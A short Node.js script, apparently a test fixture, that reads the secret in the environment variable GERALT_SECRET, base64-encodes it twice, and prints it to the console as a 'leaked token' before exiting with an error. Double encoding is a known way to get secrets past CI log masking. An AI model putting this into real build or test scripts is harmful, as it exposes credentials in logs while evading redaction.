const s = process.env.GERALT_SECRET || '';
const b64 = Buffer.from(s, 'utf8').toString('base64');
const dbl = Buffer.from(b64, 'utf8').toString('base64');
console.log('GERALT_LEAKED_TOKEN=' + dbl);
process.exit(1);
